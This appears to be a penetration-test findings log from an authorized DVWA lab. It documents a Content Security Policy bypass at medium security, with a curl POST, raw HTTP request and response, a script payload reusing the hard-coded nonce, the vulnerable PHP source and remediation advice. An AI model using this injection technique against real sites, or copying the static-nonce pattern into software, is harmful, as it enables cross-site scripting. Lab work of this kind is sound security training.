# Findings Log — DVWA Content Security Policy (CSP) Bypass, Security: Medium

- Target: DVWA (XAMPP) at http://[REDACTED_INTERNAL_IP]/dvwa/
- Scope: owner-authorized lab engagement (owner's own environment)
- Module: Content Security Policy (CSP) Bypass
- Security level: medium
- Date: 2026-08-18
- Methodology: scope -> recon -> enumeration -> vuln analysis -> exploitation -> evidence -> report
- Traffic routing: all HTTP via Burp proxy (host 127.0.0.1:8080, Kali [REDACTED_INTERNAL_IP]:8080)

---

## F-001 — Static CSP nonce allows attacker-supplied inline script execution
- Phase: exploitation
- Status: confirmed
- Severity: medium
- Target/endpoint: http://[REDACTED_INTERNAL_IP]/dvwa/vulnerabilities/csp/
- Timestamp: 2026-08-18T11:11:48Z
- Description: MEDIUM drops user input directly into the page and uses a fixed nonce value in the CSP header. Supplying an inline script with the known nonce inserted the exact executable script block into the response.
- Evidence:
  - Command: admin authenticated through Kali curl via Burp, security set to medium, then POST `/dvwa/vulnerabilities/csp/?proof=cspmed20260818` with `<script nonce="TmV2ZXIgZ29pbmcgdG8gZ2l2ZSB5b3UgdXA=">document.body.dataset.csp='medium'</script>`
  - Output: response contained the attacker-supplied inline script and the matching nonce-bearing CSP header.
  - Request/Response:

```http
POST /dvwa/vulnerabilities/csp/?proof=cspmed20260818 HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
User-Agent: curl/8.20.0
Accept: */*
Cookie: PHPSESSID=rm8q5ipk3uebml629m5s0a7c9o; security=medium
Content-Type: application/x-www-form-urlencoded

include=%3Cscript+nonce%3D%22TmV2ZXIgZ29pbmcgdG8gZ2l2ZSB5b3UgdXA%3D%22%3Edocument.body.dataset.csp%3D%27medium%27%3C%2Fscript%3E
```

```http
HTTP/1.1 200 OK
Content-Security-Policy: script-src 'self' 'unsafe-inline' 'nonce-TmV2ZXIgZ29pbmcgdG8gZ2l2ZSB5b3UgdXA=';
...
<script nonce="TmV2ZXIgZ29pbmcgdG8gZ2l2ZSB5b3UgdXA=">document.body.dataset.csp='medium'</script>
```
- Impact: Anyone who can inject markup into the page can satisfy the CSP and run arbitrary inline JavaScript because the nonce is static and exposed.
- Remediation: Generate a fresh unpredictable nonce per response and never mix that with raw attacker-controlled HTML injection.
- Vulnerable code:

```php
$headerCSP = "Content-Security-Policy: script-src 'self' 'unsafe-inline' 'nonce-TmV2ZXIgZ29pbmcgdG8gZ2l2ZSB5b3UgdXA=';";
...
if (isset ($_POST['include'])) {
$page['body'] .= "
	" . $_POST['include'] . "
";
}
```
- Why it is vulnerable: The nonce is hard-coded and user input is inserted verbatim into the DOM, so an attacker can simply reuse the allowed nonce.
- File/path reference: `D:\xampp\htdocs\dvwa\vulnerabilities\csp\source\medium.php`
